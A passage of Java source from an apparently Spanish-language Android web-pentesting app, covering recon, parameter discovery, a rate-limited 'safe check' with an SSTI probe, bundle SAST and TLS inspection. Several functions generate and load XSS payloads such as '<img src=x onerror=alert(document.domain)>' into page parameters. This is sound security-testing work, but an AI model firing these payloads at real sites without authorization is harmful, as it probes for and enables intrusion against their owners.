            long ms = System.currentTimeMillis() - start;
            return new String[]{String.valueOf(code), finalUrl, ctype, String.valueOf(body.length()), String.valueOf(ms), server == null ? "(ausente)" : server, powered == null ? "(ausente)" : powered, allow == null ? "(ausente)" : allow, fzzExtractTitle(body), body};
        } catch (Exception ignored) {
            return null;
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    // Ejecuta el recon y guarda el perfil. Devuelve false si falla.
    private boolean fzzDoRecon(String target, String ua, String cookies) {
        String[] r = fzzFetchRecon(target, ua, cookies);
        if (r == null) return false;
        fzzReconUrl = target;
        fzzReconMs = Long.parseLong(r[4]);
        fzzBaselineHas49 = r[9].contains("49");
        fzzBaselineSignatures.clear();
        String lower = r[9].toLowerCase(java.util.Locale.ROOT);
        for (String m : FZZ_SENSITIVE_MARKERS) if (lower.contains(m)) fzzBaselineSignatures.add(m);
        fzzReconProfile = "Recon: HTTP " + r[0] + " · final " + shortUrl(r[1]) + " · " + r[4] + " ms · título «" + r[8] + "» · " + r[2] + " · " + r[3] + " B · Server: " + r[5] + " · X-Powered-By: " + r[6] + " · Allow: " + r[7];
        fzzReconDone = true;
        termPrint("→ " + fzzReconProfile, Color.rgb(215, 220, 230));
        return true;
    }

    private void runFzzRecon() {
        String url = webView.getUrl();
        if (url == null) { Toast.makeText(this, "Carga una página primero", Toast.LENGTH_SHORT).show(); return; }
        if (fzzReconRunning) return;
        fzzReconRunning = true;
        final String target = url;
        final String ua = webView.getSettings().getUserAgentString();
        final String cookies = android.webkit.CookieManager.getInstance().getCookie(target);
        termPrint("$ fzz recon → " + shortUrl(target), NEON_BLUE);
        renderNow();
        new Thread(() -> {
            boolean ok = fzzDoRecon(target, ua, cookies);
            runOnUiThread(() -> {
                fzzReconRunning = false;
                if (!ok) { fzzReconProfile = "Recon falló: sin respuesta del objetivo."; termPrint("✗ recon falló: sin respuesta", Color.rgb(255, 120, 120)); }
                renderNow();
            });
        }).start();
    }

    // Auto-parámetros de FZZ: nombres de la query string + campos
    // input/textarea/select de la página (vía JS en el WebView) +
    // campos de formularios ya descubiertos en Cobertura. Deduplica,
    // tope de 32. Sin candidatos, la ejecución se detiene.
    private void runFzzAutoParams() {
        String url = webView.getUrl();
        if (url == null) { Toast.makeText(this, "Carga una página primero", Toast.LENGTH_SHORT).show(); return; }
        java.util.LinkedHashSet<String> found = new java.util.LinkedHashSet<>();
        java.util.Set<String> q = Uri.parse(url).getQueryParameterNames();
        if (q != null) found.addAll(q);
        for (String f : coverageFormFields) {
            String[] parts = f.split("\\|");
            if (parts.length >= 2 && !parts[1].isEmpty()) found.add(parts[1]);
        }
        final java.util.LinkedHashSet<String> base = found;
        webView.evaluateJavascript("(function(){var s=new Set();try{var q=new URLSearchParams(location.search);q.forEach(function(v,k){s.add(k)});document.querySelectorAll('input,textarea,select').forEach(function(e){if(e.name)s.add(e.name)})}catch(e){}return JSON.stringify(Array.from(s));})()", value -> {
            try {
                org.json.JSONArray arr = new org.json.JSONArray(unquote(value));
                for (int i = 0; i < arr.length(); i++) base.add(arr.optString(i));
            } catch (Exception ignored) { }
            fzzAutoParams.clear();
            for (String n : base) { if (!n.isEmpty() && fzzAutoParams.size() < 32) fzzAutoParams.add(n); }
            fzzAutoParamsDone = true;
            termPrint("$ fzz auto-parámetros → " + fzzAutoParams.size() + " candidato(s)" + (fzzAutoParams.isEmpty() ? " (sin candidatos: no se adivinan nombres)" : ": " + android.text.TextUtils.join(", ", fzzAutoParams)), fzzAutoParams.isEmpty() ? Color.rgb(255, 205, 100) : Color.rgb(105, 205, 150));
            renderNow();
        });
    }

    // Comprobación segura de FZZ: cargas NO destructivas, con pausa
    // de 0,5 s entre solicitudes, timeout de 10 s y máx. 50
    // solicitudes por ejecución. Por parámetro: (1) token sintético
    // único de reflexión — exige que aparezca en la respuesta,
    // confianza alta; (2) SSTI aritmética {{7*7}} — exige el 49 y
    // que la línea base no lo contuviera, confianza media; (3)
    // marcadores sensibles y anomalía de tiempo en la misma
    // respuesta, confianza baja. Sin comandos de sistema, sin
    // lectura de archivos, sin extracción. Si el recon previo
    // falla, no se envía ningún payload.
    private void runFzzSafeCheck() {
        String url = webView.getUrl();
        if (url == null) { Toast.makeText(this, "Carga una página primero", Toast.LENGTH_SHORT).show(); return; }
        if (fzzSafeRunning) return;
        fzzSafeRunning = true;
        final String target = url;
        final String ua = webView.getSettings().getUserAgentString();
        final String cookies = android.webkit.CookieManager.getInstance().getCookie(target);
        final String targetShort = shortUrl(target);
        termPrint("$ fzz safe-check → " + targetShort, NEON_BLUE);
        termPrint("! Solo en objetivos autorizados. Cargas no destructivas: indicadores, no prueba de explotación.", Color.rgb(255, 205, 100));
        renderNow();
        new Thread(() -> {
            if (!fzzReconDone) {
                termPrint("→ recon previo (una GET)…", Color.rgb(215, 220, 230));
                if (!fzzDoRecon(target, ua, cookies)) {
                    termPrint("✗ recon falló: no se envían payloads", Color.rgb(255, 120, 120));
                    fzzSafeRunning = false;
                    runOnUiThread(() -> { fzzSafeStatus = "Recon falló: comprobación detenida sin enviar payloads."; if (activePanel.equals("OWASP") || activePanel.equals("TERMINAL")) renderNow(); });
                    return;
                }
            }
            java.util.ArrayList<String> params = new java.util.ArrayList<>();
            if (fzzAutoParamsDone && !fzzAutoParams.isEmpty()) params.addAll(fzzAutoParams);
            else { java.util.Set<String> q = Uri.parse(target).getQueryParameterNames(); if (q != null) params.addAll(q); }
            if (params.isEmpty()) {
                termPrint("→ sin parámetros: la ejecución se detiene, no se adivinan nombres", Color.rgb(255, 205, 100));
                fzzSafeRunning = false;
                fzzSafeExecuted = true;
                runOnUiThread(() -> { fzzSafeStatus = "Sin parámetros candidatos: comprobación detenida sin enviar payloads."; if (activePanel.equals("OWASP") || activePanel.equals("TERMINAL")) renderNow(); });
                return;
            }
            String token = "fzz" + (System.currentTimeMillis() % 100000) + "x7";
            String normUrl = normalizeScanUrl(target);
            fzzSafeRequests = 0;
            int checked = 0;
            for (String name : params) {
                if (!fzzSafeRunning) break;
                if (fzzSafeRequests >= fzzSafeMaxRequests) { termPrint("→ límite de " + fzzSafeMaxRequests + " solicitudes alcanzado", Color.rgb(255, 205, 100)); break; }
                checked++;
                final String fName = name;
                termPrint("$ fzz «" + name + "» → " + targetShort, NEON_BLUE);
                // 1. Reflexión con token único (confianza alta).
                if (fzzSafeRunning && fzzSafeRequests < fzzSafeMaxRequests) {
                    String[] r = fzzProbeTimed(urlWithParam(target, name, token), ua, cookies);
                    fzzSafeRequests++;
                    if (r != null) {
                        long ms = Long.parseLong(r[2]);
                        if (r[1].contains(token)) {
                            termPrint("  reflejo: token único presente en «" + name + "» (confianza alta)", Color.rgb(105, 205, 150));
                            final String detail = "token único reflejado en «" + fName + "» · " + targetShort + " · HTTP " + r[0] + " · fragmento: " + snippetAround(r[1], token);
                            runOnUiThread(() -> fzzAddFinding("reflect|" + normUrl + "|" + fName, "[INFO]", "fzz-reflect", "alta", detail));
                        } else termPrint("  reflejo: token ausente en «" + name + "»", Color.rgb(215, 220, 230));
                        String lower = r[1].toLowerCase(java.util.Locale.ROOT);
                        for (String m : FZZ_SENSITIVE_MARKERS) {
                            if (lower.contains(m) && !fzzBaselineSignatures.contains(m)) {
                                final String mm = m;
                                final String detail2 = "marcador «" + mm + "» en la respuesta de «" + fName + "», ausente en la línea base · " + targetShort;
                                runOnUiThread(() -> fzzAddFinding("marker|" + mm + "|" + normUrl + "|" + fName, "[INFO]", "fzz-marker", "baja", detail2));
                            }
                        }
                        if (ms > fzzReconMs * 2 + 1000 && ms >= 2000) {
                            final String detail3 = "anomalía de tiempo en «" + fName + "»: " + ms + " ms frente a base " + fzzReconMs + " ms · " + targetShort;
                            runOnUiThread(() -> fzzAddFinding("time|" + normUrl + "|" + fName, "[INFO]", "fzz-time", "baja", detail3));
                        }
                    } else termPrint("  reflejo: sin respuesta en «" + name + "»", Color.rgb(215, 220, 230));
                    fzzPause();
                }
                // 2. SSTI aritmética controlada {{7*7}} → 49.
                if (fzzSafeRunning && fzzSafeRequests < fzzSafeMaxRequests) {
                    String[] r = fzzProbeTimed(urlWithParam(target, name, "{{7*7}}"), ua, cookies);
                    fzzSafeRequests++;
                    if (r != null && r[1].contains("49") && !fzzBaselineHas49) {
                        termPrint("  ssti: 7*7=49 en «" + name + "» (confianza media)", Color.rgb(255, 205, 100));
                        final String detail = "SSTI: {{7*7}} devolvió 49 en «" + fName + "» (la línea base no contenía 49) · " + targetShort + " · HTTP " + r[0];
                        runOnUiThread(() -> fzzAddFinding("ssti|" + normUrl + "|" + fName, "[MEDIO]", "fzz-ssti", "media", detail));
                    } else if (r != null && r[1].contains("49") && fzzBaselineHas49) {
                        termPrint("  ssti: 49 ya estaba en la línea base en «" + name + "» (falso positivo evitado)", Color.rgb(215, 220, 230));
                    } else termPrint("  ssti: sin resultado 49 en «" + name + "»", Color.rgb(215, 220, 230));
                    fzzPause();
                }
            }
            fzzSafeRunning = false;
            fzzSafeExecuted = true;
            final int totalReq = fzzSafeRequests;
            final int totalInd = fzzFindings.size();
            final int totalChecked = checked;
            runOnUiThread(() -> {
                fzzSafeStatus = "Comprobación segura terminada: " + totalChecked + " parámetros, " + totalReq + " solicitudes, " + totalInd + " indicadores (alta " + fzzConfidenceCount("alta") + " · media " + fzzConfidenceCount("media") + " · baja " + fzzConfidenceCount("baja") + ").";
                termPrint("$ fzz terminado: " + totalReq + " solicitudes · " + totalInd + " indicadores", Color.rgb(105, 205, 150));
                if (activePanel.equals("TERMINAL") || activePanel.equals("OWASP")) renderNow();
            });
        }).start();
    }

    // SAST de FZZ sobre los bundles cargados (máx. 5, hasta 200 KB
    // cada uno, como los sumideros). Reglas conservadoras con línea
    // aproximada y fragmento. Solo indicadores, revisión manual.
    private void runFzzSast() {
        if (jsBundlesJson == null) { Toast.makeText(this, "Primero analiza los bundles JS", Toast.LENGTH_SHORT).show(); return; }
        if (fzzSastRunning) return;
        final java.util.ArrayList<String> urls = bundleUrls();
        if (urls.isEmpty()) { Toast.makeText(this, "No hay bundles para analizar", Toast.LENGTH_SHORT).show(); return; }
        fzzSastRunning = true;
        fzzSastResults = "Analizando SAST en " + Math.min(urls.size(), 5) + " bundles…";
        renderNow();
        new Thread(() -> {
            java.util.ArrayList<String> found = new java.util.ArrayList<>();
            int limit = Math.min(urls.size(), 5);
            for (int i = 0; i < limit; i++) {
                String url = urls.get(i);
                String shortName = bundleShortName(url);
                String src = fetchBundleText(url);
                if (src == null) continue;
                for (String[] rule : FZZ_SAST_RULES) {
                    int idx = src.indexOf(rule[1]);
                    if (idx < 0) continue;
                    int line = 1;
                    for (int k = 0; k < idx; k++) if (src.charAt(k) == '\n') line++;
                    String frag = src.substring(Math.max(0, idx - 40), Math.min(src.length(), idx + 80)).replace('\n', ' ').replace('\r', ' ').trim();
                    if (frag.length() > 120) frag = frag.substring(0, 120);
                    found.add(rule[0] + " · " + shortName + " · línea " + line + " · " + rule[2] + " · " + rule[3] + " · «" + frag + "»");
                }
            }
            final java.util.ArrayList<String> results = found;
            runOnUiThread(() -> {
                fzzSastRunning = false;
                fzzSastFindings = results;
                fzzSastResults = results.isEmpty() ? "SAST: sin indicadores en los bundles analizados (revisión manual; no prueban explotación)." : "SAST: " + results.size() + " indicador(es) en bundles (revisión manual; no prueban explotación).";
                renderNow();
            });
        }).start();
    }

    private String urlWithParam(String baseUrl, String name, String value) {
        Uri u = Uri.parse(baseUrl);
        android.net.Uri.Builder b = u.buildUpon().clearQuery();
        for (String n : u.getQueryParameterNames()) {
            if (n.equals(name)) continue;
            b.appendQueryParameter(n, u.getQueryParameter(n));
        }
        b.appendQueryParameter(name, value);
        return b.build().toString();
    }

    // Petición GET directa (sin WebView): devuelve {código, cuerpo} o
    // null si no hay respuesta. La usan el WAF forzado y las pruebas de
    // parámetros de la terminal.
    private String[] directProbe(String urlStr, String ua) {
        java.net.HttpURLConnection conn = null;
        try {
            conn = (java.net.HttpURLConnection) new java.net.URL(urlStr).openConnection();
            conn.setConnectTimeout(6000);
            conn.setReadTimeout(8000);
            conn.setRequestProperty("User-Agent", ua);
            conn.setInstanceFollowRedirects(true);
            int code = conn.getResponseCode();
            java.io.InputStream in;
            try { in = conn.getInputStream(); } catch (Exception e) { in = conn.getErrorStream(); }
            String body = "";
            if (in != null) {
                java.io.ByteArrayOutputStream buf = new java.io.ByteArrayOutputStream();
                byte[] chunk = new byte[8192];
                int read, total = 0;
                while ((read = in.read(chunk)) != -1 && total < 32 * 1024) { buf.write(chunk, 0, read); total += read; }
                in.close();
                body = new String(buf.toByteArray(), java.nio.charset.StandardCharsets.UTF_8);
            }
            return new String[]{String.valueOf(code), body};
        } catch (Exception ignored) {
            return null;
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    // Avanza el escaneo solo si el paso que terminó es el que está en
    // curso: así una comprobación tardía no salta el paso siguiente.
    private void advanceScanIfCurrent(String step) {
        if (!scanRunning) return;
        if (scanStepIndex <= 0) return;
        if (scanStepIndex - 1 >= scanSteps.size()) return;
        if (!scanSteps.get(scanStepIndex - 1).equals(step)) return;
        advanceScanForStep(scanCurrentId);
    }

    // Ejecuta un payload generado: las entradas que son una URL con
    // payload se cargan en el navegador (reflejo real); el resto se
    // prueba en el contenedor oculto como antes.
    private void runGeneratedPayload(String value, String context) {
        if (value.startsWith("http://") || value.startsWith("https://")) {
            xssAlertText = null;
            xssTestActive = true;
            xssTestResult = "Cargando URL con payload… si el parámetro se refleja y ejecuta el evento, el diálogo aparecerá aquí.";
            webView.loadUrl(value);
            renderNow();
            webView.postDelayed(() -> {
                if (xssAlertText != null) {
                    xssTestResult = "VULNERABLE — el payload ejecutó JavaScript y disparó un diálogo con el texto: «" + xssAlertText + "».";
                } else {
                    xssTestResult = "Sin ejecución: la URL cargó sin disparar alert en 5 s. El parámetro puede no reflejarse o el payload fue neutralizado.";
                }
                xssTestActive = false;
                renderNow();
            }, 5000);
        } else {
            xssPayload = value;
            xssTestContext = context;
            testXssPayload();
        }
    }

    // Payloads desde eventos (v3.2): lee los manejadores on* que la
    // página usa de verdad (onclick, onload, onerror…) y crea un payload
    // con ese evento en la etiqueta que lo lleva.
    private void generatePayloadsFromEvents() {
        if (webView.getUrl() == null) { Toast.makeText(this, "Carga una página primero", Toast.LENGTH_SHORT).show(); return; }
        termPrint("$ payloads eventos → " + shortUrl(webView.getUrl()), NEON_BLUE);
        String js = "(function(){var out={};try{var els=document.querySelectorAll('*');for(var i=0;i<els.length;i++){var a=els[i].attributes;for(var j=0;j<a.length;j++){var n=a[j].name.toLowerCase();if(n.indexOf('on')===0&&n.length>2&&!out[n])out[n]=els[i].tagName.toLowerCase();}}}catch(e){}return JSON.stringify(out);})()";
        webView.evaluateJavascript(js, value -> {
            int added = 0;
            java.util.ArrayList<String> found = new java.util.ArrayList<>();
            try {
                org.json.JSONObject data = new org.json.JSONObject(unquote(value));
                java.util.Iterator<String> keys = data.keys();
                while (keys.hasNext() && added < 6) {
                    String ev = keys.next();
                    String tag = data.optString(ev, "div");
                    String[] p = payloadForEvent(ev, tag);
                    if (p == null) continue;
                    int before = jsPayloadValues.size();
                    addPayload(p[0], p[1], "etiqueta");
                    if (jsPayloadValues.size() > before) { added++; found.add(ev + " en <" + tag + ">"); }
                }
            } catch (Exception ignored) { }
            if (added > 0) jsGenSourceResult = "Eventos: " + added + " payloads añadidos (" + String.join(", ", found) + "). Toca uno para probarlo.";
            else jsGenSourceResult = "Sin manejadores de eventos (on*) en la página o la lista ya está llena (máx. 20).";
            termPrint("→ eventos: " + added + " payloads añadidos", added > 0 ? Color.rgb(105, 205, 150) : Color.rgb(215, 220, 230));
            renderNow();
        });
    }

    private String[] payloadForEvent(String ev, String tag) {
        switch (ev) {
            case "onload": return new String[]{"Evento onload en <" + tag + ">", "<svg onload=alert(document.domain)>"};
            case "onerror": return new String[]{"Evento onerror en <" + tag + ">", "<img src=x onerror=alert(document.domain)>"};
            case "onfocus": return new String[]{"Evento onfocus en <" + tag + ">", "<input autofocus onfocus=alert(document.domain)>"};
            case "ontoggle": return new String[]{"Evento ontoggle en <" + tag + ">", "<details open ontoggle=alert(document.domain)>"};
            case "onbegin": return new String[]{"Evento onbegin en <" + tag + ">", "<svg><animate onbegin=alert(document.domain) attributeName=x dur=1s>"};
            case "onclick": return new String[]{"Evento onclick en <" + tag + "> [clic]", "<a href=\"#\" onclick=alert(document.domain)>clic</a>"};
            case "onmouseover": case "onmouseenter": case "onmouseleave":
                return new String[]{"Evento " + ev + " en <" + tag + "> [ratón]", "<div " + ev + "=alert(document.domain)>pasa el ratón</div>"};
            case "oninput": case "onchange":
                return new String[]{"Evento " + ev + " en <" + tag + "> [tecla]", "<input " + ev + "=alert(document.domain)>"};
            case "onpointerdown": case "ontouchstart":
                return new String[]{"Evento " + ev + " en <" + tag + "> [clic]", "<div " + ev + "=alert(document.domain)>toca aquí</div>"};
            case "onanimationstart":
                return new String[]{"Evento onanimationstart en <" + tag + ">", "<style>@keyframes x{}</style><div style=\"animation-name:x;animation-duration:1s\" onanimationstart=alert(document.domain)>"};
            default:
                return new String[]{"Evento " + ev + " en <" + tag + "> [interacción]", "<" + tag + " " + ev + "=alert(document.domain)>"};
        }
    }

    // Payloads desde el registro (v3.2): toma los parámetros GET de las
    // URLs del registro de solicitudes (y de la página actual) y crea
    // una URL con el payload clásico en cada uno (máx. 4).
    private void generatePayloadsFromLog() {
        java.util.LinkedHashMap<String, String> params = new java.util.LinkedHashMap<>();
        String pageUrl = webView.getUrl();
        if (pageUrl != null) collectLogParams(pageUrl, params);
        synchronized (repeaterRecent) {
            for (String[] rec : repeaterRecent) {
                if (rec.length >= 2) collectLogParams(rec[1], params);
            }
        }
        int added = 0;
        java.util.ArrayList<String> names = new java.util.ArrayList<>();
        for (java.util.Map.Entry<String, String> e : params.entrySet()) {
            if (added >= 4) break;
            String url = urlWithParam(e.getValue(), e.getKey(), "<img src=x onerror=alert(document.domain)>");
            int before = jsPayloadValues.size();
            addPayload("URL con payload en «" + e.getKey() + "» (registro)", url, "etiqueta");
            if (jsPayloadValues.size() > before) { added++; names.add(e.getKey()); }
        }
        if (added > 0) jsGenSourceResult = "Registro: " + added + " URLs con payload creadas (parámetros " + String.join(", ", names) + "). Toca una para cargarla en el navegador.";
        else jsGenSourceResult = "Sin parámetros GET en el registro de solicitudes ni en la página actual, o la lista ya está llena (máx. 20).";
        termPrint("$ payloads registro → " + added + " URLs", added > 0 ? Color.rgb(105, 205, 150) : Color.rgb(215, 220, 230));
        renderNow();
    }

    private void collectLogParams(String url, java.util.Map<String, String> out) {
        try {
            Uri u = Uri.parse(url);
            for (String n : u.getQueryParameterNames()) if (!out.containsKey(n)) out.put(n, url);
        } catch (Exception ignored) { }
    }

    // Payloads desde la consola (v3.2): busca identificadores de errores
    // («X is not defined») y URLs con parámetros en los mensajes de la
    // consola y crea payloads que los usan.
    private void generatePayloadsFromConsole() {
        java.util.LinkedHashSet<String> idents = new java.util.LinkedHashSet<>();
        java.util.LinkedHashMap<String, String> urls = new java.util.LinkedHashMap<>();
        java.util.regex.Pattern identPat = java.util.regex.Pattern.compile("([A-Za-z_$][A-Za-z0-9_$]*) is not defined");
        java.util.regex.Pattern urlPat = java.util.regex.Pattern.compile("https?://[^\\s\"'<>]+");
        synchronized (consoleRecords) {
            for (int i = consoleRecords.size() - 1; i >= 0 && (idents.size() < 3 || urls.size() < 2); i--) {
                String entry = consoleRecords.get(i);
                java.util.regex.Matcher m = identPat.matcher(entry);
                while (m.find() && idents.size() < 3) idents.add(m.group(1));
                java.util.regex.Matcher u = urlPat.matcher(entry);
                while (u.find() && urls.size() < 2) {
                    String url = u.group(0);
                    try { if (!Uri.parse(url).getQueryParameterNames().isEmpty() && !urls.containsKey(url)) urls.put(url, url); } catch (Exception ignored) { }
                }
            }
        }
        int added = 0;
        java.util.ArrayList<String> what = new java.util.ArrayList<>();
        for (String id : idents) {
            if (added >= 6) break;
            int before = jsPayloadValues.size();
            addPayload("Consola: «" + id + "» no definido → typeof", "javascript:alert(typeof " + id + ")", "script");
            if (jsPayloadValues.size() > before) { added++; what.add("typeof " + id); }
            before = jsPayloadValues.size();
            addPayload("Consola: «" + id + "» no definido → onerror", "<img src=x onerror=alert(typeof " + id + ")>", "etiqueta");
            if (jsPayloadValues.size() > before) { added++; what.add("onerror " + id); }
        }
        for (java.util.Map.Entry<String, String> e : urls.entrySet()) {
            if (added >= 6) break;
            try {
                String first = Uri.parse(e.getKey()).getQueryParameterNames().iterator().next();
                String url = urlWithParam(e.getKey(), first, "<img src=x onerror=alert(document.domain)>");
                int before = jsPayloadValues.size();
                addPayload("Consola: URL con payload en «" + first + "»", url, "etiqueta");
                if (jsPayloadValues.size() > before) { added++; what.add("URL «" + first + "»"); }
            } catch (Exception ignored) { }
        }
        if (added > 0) jsGenSourceResult = "Consola: " + added + " payloads añadidos (" + String.join(", ", what) + "). Toca uno para probarlo.";
        else jsGenSourceResult = "Sin identificadores («X is not defined») ni URLs con parámetros en la consola, o la lista ya está llena (máx. 20).";
        termPrint("$ payloads consola → " + added + " añadidos", added > 0 ? Color.rgb(105, 205, 150) : Color.rgb(215, 220, 230));
        renderNow();
    }

    private String oneLine(String s) {
        if (s == null) return "";
        String t = s.replace("\n", " | ");
        return t.length() > 140 ? t.substring(0, 140) + "…" : t;
    }

    // Consola (v3.6): los errores recientes a la terminal; si no hay
    // errores, los últimos registros tal cual.
    private void termDumpConsole() {
        termPrint("$ consola --errores", NEON_BLUE);
        int shown = 0;
        synchronized (consoleRecords) {
            for (int i = consoleRecords.size() - 1; i >= 0 && shown < 10; i--) {
                String entry = consoleRecords.get(i);
                if (!entry.contains("ERROR")) continue;
                termPrint("  " + oneLine(entry), Color.rgb(255, 120, 120));
                shown++;
            }
            if (shown == 0) {
                for (int i = consoleRecords.size() - 1; i >= 0 && shown < 5; i--) {
                    termPrint("  " + oneLine(consoleRecords.get(i)), Color.rgb(215, 220, 230));
                    shown++;
                }
            }
        }
        if (shown == 0) termPrint("→ sin registros en la consola", Color.LTGRAY);
        else termPrint("→ " + shown + " registros", Color.rgb(215, 220, 230));
    }

    // Solicitudes (v3.6): los eventos CDP Network recientes a la terminal.
    private void termDumpNetwork() {
        termPrint("$ solicitudes --recientes", NEON_BLUE);
        int shown = 0;
        synchronized (cdpNetworkRecords) {
            for (int i = cdpNetworkRecords.size() - 1; i >= 0 && shown < 10; i--) {
                termPrint("  " + oneLine(cdpNetworkRecords.get(i)), Color.rgb(215, 220, 230));
                shown++;
            }
        }
        if (shown == 0) termPrint("→ sin peticiones registradas (carga una página primero)", Color.LTGRAY);
        else termPrint("→ " + shown + " peticiones", Color.rgb(215, 220, 230));
    }

    // JS y bundles (v3.6): analiza los bundles y luego genera payloads.
    private void termRunJs() {
        if (webView.getUrl() == null) { Toast.makeText(this, "Carga una página primero", Toast.LENGTH_SHORT).show(); return; }
        if (terminalRunning) return;
        terminalRunning = true;
        termPrint("$ js --analizar --payloads", NEON_BLUE);
        renderNow();
        final String before = jsBundlesJson;
        new Thread(() -> {
            runOnUiThread(() -> analyzeJsBundles());
            long deadline = System.currentTimeMillis() + 10000;
            while (System.currentTimeMillis() < deadline && jsBundlesJson == before) {
                try { Thread.sleep(300); } catch (InterruptedException ignored) { return; }
            }
            runOnUiThread(() -> {
                generatePayloadsFromBundles();
                termPrint("→ bundles: " + (jsBundlesSummary == null ? "sin resumen" : oneLine(jsBundlesSummary.split("\n")[0])) + " · payloads generados: " + jsPayloadValues.size(), Color.rgb(215, 220, 230));
            });
            runOnUiThread(() -> {
                terminalRunning = false;
                termPrint("$ js terminado", Color.rgb(105, 205, 150));
                if (activePanel.equals("TERMINAL")) renderNow();
            });
        }).start();
    }

    // Recon (v3.6): DNS, mapa del sitio y tecnologías, en orden.
    private void termRunRecon() {
        if (webView.getUrl() == null) { Toast.makeText(this, "Carga una página primero", Toast.LENGTH_SHORT).show(); return; }
        if (terminalRunning) return;
        terminalRunning = true;
        termPrint("$ recon --dns --mapa --tecnologias --tls", NEON_BLUE);
        renderNow();
        new Thread(() -> {
            runOnUiThread(() -> resolveDns());
            waitTerminalFlag(3);
            runOnUiThread(() -> crawlSite());
            waitTerminalFlag(4);
            runOnUiThread(() -> detectTech());
            waitTerminalFlag(0);
            runOnUiThread(() -> inspectTls());
            waitTerminalFlag(5);
            runOnUiThread(() -> {
                terminalRunning = false;
                termPrint("$ recon terminado", Color.rgb(105, 205, 150));
                if (activePanel.equals("TERMINAL")) renderNow();
            });
        }).start();
    }

    // VPN (v3.6): estado del túnel y apps instaladas.
    private void termCheckVpn() {
        termPrint("$ vpn --estado", NEON_BLUE);
        boolean tsInstalled = isAppInstalled(TAILSCALE_PACKAGE);
        boolean tsConnected = tsInstalled && isTailscaleConnected();
        termPrint("  Tailscale: " + (tsInstalled ? (tsConnected ? "instalado · CONECTADO (IP 100.64.0.0/10)" : "instalado · desconectado") : "no instalado"), tsConnected ? Color.rgb(105, 205, 150) : Color.rgb(215, 220, 230));
        termPrint("  Cloudflare One: " + (isAppInstalled(CLOUDFLARE_ONE_PACKAGE) ? "instalado" : "no instalado"), Color.rgb(215, 220, 230));
        termPrint("  1.1.1.1 (WARP): " + (isAppInstalled(WARP_PACKAGE) ? "instalado" : "no instalado"), Color.rgb(215, 220, 230));
    }

    // Reporte (v3.6): genera el reporte y deja el resumen en la terminal.
    private void termRunReport() {
        termPrint("$ reporte --resumen", NEON_BLUE);
        String text = buildReportText();
        if (text == null || text.isEmpty()) { termPrint("→ sin reporte", Color.LTGRAY); return; }
        int findings = scanFindings.size() + intruderFindings.size();
        termPrint("→ hallazgos: " + findings + " (escaneo " + scanFindings.size() + " · Intruso " + intruderFindings.size() + ")", findings > 0 ? Color.rgb(255, 205, 100) : Color.rgb(105, 205, 150));
        String[] lines = text.split("\n");
        int printed = 0;
        for (int i = 0; i < lines.length && printed < 12; i++) {
            String l = lines[i].trim();
            if (l.isEmpty()) continue;
            termPrint("  " + oneLine(l), Color.rgb(215, 220, 230));
            printed++;
        }
    }

    // TLS y certificado (v3.7): conexión TCP/TLS directa con el servidor
    // de la página actual. Muestra versión TLS, cifrado y cadena de
    // certificados. No descifra el tráfico del WebView: para eso haría
    // falta un proxy MITM con una CA instalada por el usuario.
    private void inspectTls() {
        String url = webView.getUrl();
        if (url == null) { Toast.makeText(this, "Carga una página primero", Toast.LENGTH_SHORT).show(); return; }
        if (tlsChecking) return;
        tlsChecking = true;
        tlsResults = "Conectando TLS a " + shortUrl(url) + "…";
        termPrint("$ tls " + shortUrl(url), NEON_BLUE);
        renderNow();
        final String target = url;
        new Thread(() -> {
            String result;
            try {
                java.net.URL u = new java.net.URL(target);
                if (!"https".equalsIgnoreCase(u.getProtocol())) {
                    result = "La página actual es HTTP (sin TLS). Carga una página HTTPS para inspeccionar su certificado.";
                } else {
                    String host = u.getHost();
                    int port = u.getPort() > 0 ? u.getPort() : 443;
                    javax.net.ssl.SSLSocketFactory factory = (javax.net.ssl.SSLSocketFactory) javax.net.ssl.SSLSocketFactory.getDefault();
                    javax.net.ssl.SSLSocket socket = (javax.net.ssl.SSLSocket) factory.createSocket(host, port);
                    try {
                        socket.setSoTimeout(8000);
                        socket.startHandshake();
                        javax.net.ssl.SSLSession session = socket.getSession();
                        StringBuilder out = new StringBuilder();
                        out.append("TLS ").append(session.getProtocol()).append(" · ").append(session.getCipherSuite()).append("\n");
                        java.security.cert.Certificate[] chain = session.getPeerCertificates();
                        for (int i = 0; i < chain.length; i++) {
                            java.security.cert.X509Certificate cert = (java.security.cert.X509Certificate) chain[i];
                            out.append(i == 0 ? "Certificado del servidor:\n" : "Intermedio " + i + ":\n");
                            out.append("• Sujeto: ").append(cert.getSubjectX500Principal().getName()).append("\n");
                            out.append("• Emisor: ").append(cert.getIssuerX500Principal().getName()).append("\n");
                            out.append("• Válido: ").append(cert.getNotBefore()).append(" → ").append(cert.getNotAfter()).append("\n");
                            out.append("• Serie: ").append(cert.getSerialNumber().toString(16)).append("\n");
                            out.append("• Huella SHA-256: ").append(sha256Hex(cert.getEncoded())).append("\n");
                        }
                        result = out.toString();
                    } finally {
                        try { socket.close(); } catch (Exception ignored) { }
                    }
                }
            } catch (Exception e) {
                result = "No se pudo inspeccionar TLS: " + e.getMessage();
            }
            final String fResult = result;
            runOnUiThread(() -> {
                tlsChecking = false;
                tlsResults = fResult;
                termPrint("→ " + oneLine(fResult.split("\n")[0]), fResult.startsWith("TLS ") ? Color.rgb(105, 205, 150) : Color.rgb(255, 120, 120));
                if (activePanel.equals("RECON")) renderNow();
            });
        }).start();
    }

    private String sha256Hex(byte[] data) {
        try {
            byte[] hash = java.security.MessageDigest.getInstance("SHA-256").digest(data);
            StringBuilder out = new StringBuilder();
            for (int i = 0; i < hash.length; i++) {
                if (i > 0) out.append(':');
                out.append(String.format(java.util.Locale.US, "%02X", hash[i] & 0xff));
            }
            return out.toString();
        } catch (Exception e) {
            return "?";
        }
    }

    private void analyzeJsBundles() {
        String js = "JSON.stringify((function(){"
                + "var list = performance.getEntriesByType('resource').filter(function(e){"
                + "return e.initiatorType === 'script' || /\\.js(\\?|#|$)/i.test(e.name);"
                + "}).map(function(e){"
                + "return {url: e.name, kb: Math.round((e.transferSize || 0) / 102.4) / 10, ms: Math.round(e.duration)};"
                + "});"
                + "var totalKb = list.reduce(function(a, b){ return a + b.kb; }, 0);"
                + "var slowest = list.slice().sort(function(a, b){ return b.ms - a.ms; }).slice(0, 5);"
                + "return {count: list.length, totalKb: Math.round(totalKb * 10) / 10, slowest: slowest, items: list.slice(0, 50)};"
                + "})())";
        webView.evaluateJavascript(js, value -> {
            jsBundlesJson = unquote(value);
            jsBundlesSummary = formatJsBundles(jsBundlesJson);
